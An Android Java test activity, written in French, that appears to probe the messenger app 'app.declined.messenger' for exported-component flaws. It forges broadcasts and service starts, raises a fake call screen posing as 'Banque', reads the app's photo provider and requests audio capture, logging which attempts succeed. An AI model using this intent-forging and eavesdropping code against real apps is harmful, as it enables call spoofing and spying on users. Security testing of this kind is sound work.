package essai.espion;
import android.app.Activity;
import android.content.*;
import android.media.*;
import android.media.projection.MediaProjectionManager;
import android.os.*;
import android.util.Log;
/** Intentions forgees contre Declined, et demande de capture du son. `--es quoi forger|son|temoin` */
public class Facade extends Activity {
    static final String D = "app.declined.messenger";
    void essai(String nom, Runnable r) { try { r.run(); Log.i("ESPION", "forge " + nom + " : ACCEPTE"); } catch (Exception e) { Log.i("ESPION", "forge " + nom + " : refuse, " + e.getClass().getSimpleName()); } }
    ComponentName c(String n) { return new ComponentName(D, D + "." + n); }
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        String q = getIntent().getStringExtra("quoi"), salon = getIntent().getStringExtra("salon");
        if ("forger".equals(q)) {
            for (String n : new String[] {"Refus", "Raccrocher", "Reveil", "Suite", "Demarrage"}) essai("diffusion " + n, () -> sendBroadcast(new Intent().setComponent(c(n)).putExtra("salon", salon)));
            essai("ecran d'appel", () -> startActivity(new Intent().setComponent(c("AppelActivity")).putExtra("salon", salon).putExtra("nom", "Banque")));
            for (String n : new String[] {"Liaison", "Appel"}) essai("service " + n, () -> startForegroundService(new Intent().setComponent(c(n))));
            essai("tuile", () -> { if (!bindService(new Intent().setComponent(c("Tuile")), new ServiceConnection() { public void onServiceConnected(ComponentName a, IBinder i) {} public void onServiceDisconnected(ComponentName a) {} }, 1)) throw new SecurityException(); });
            essai("photo", () -> { try { getContentResolver().openInputStream(android.net.Uri.parse("content://" + D + ".photo/photo/photo.jpg")).close(); } catch (java.io.IOException e) { throw new RuntimeException(e); } });
            essai("fenetre avec un faux appel a decrocher", () -> startActivity(new Intent().setComponent(c("MainActivity")).putExtra("repondre", salon).putExtra("salon", salon).putExtra("jeton", "devine")));
        } else if ("son".equals(q)) startActivityForResult(getSystemService(MediaProjectionManager.class).createScreenCaptureIntent(), 1);
        else if ("temoin".equals(q)) { // ce que la capture entend d'une appli ordinaire
            int n = 44100 * 6; short[] s = new short[n]; for (int i = 0; i < n; i++) s[i] = (short) (Math.sin(i * 0.06) * 12000);
            AudioTrack t = new AudioTrack(new AudioAttributes.Builder().setUsage(AudioAttributes.USAGE_MEDIA).build(), new AudioFormat.Builder().setEncoding(2).setSampleRate(44100).setChannelMask(4).build(), n * 2, AudioTrack.MODE_STATIC, 0); t.write(s, 0, n); t.play(); Log.i("ESPION", "temoin joue");
        }
    }
    protected void onActivityResult(int r, int code, Intent d) { if (code == -1) startForegroundService(new Intent(this, Oreille.class).putExtra("accord", d)); else Log.i("ESPION", "capture refusee"); finish(); }
}
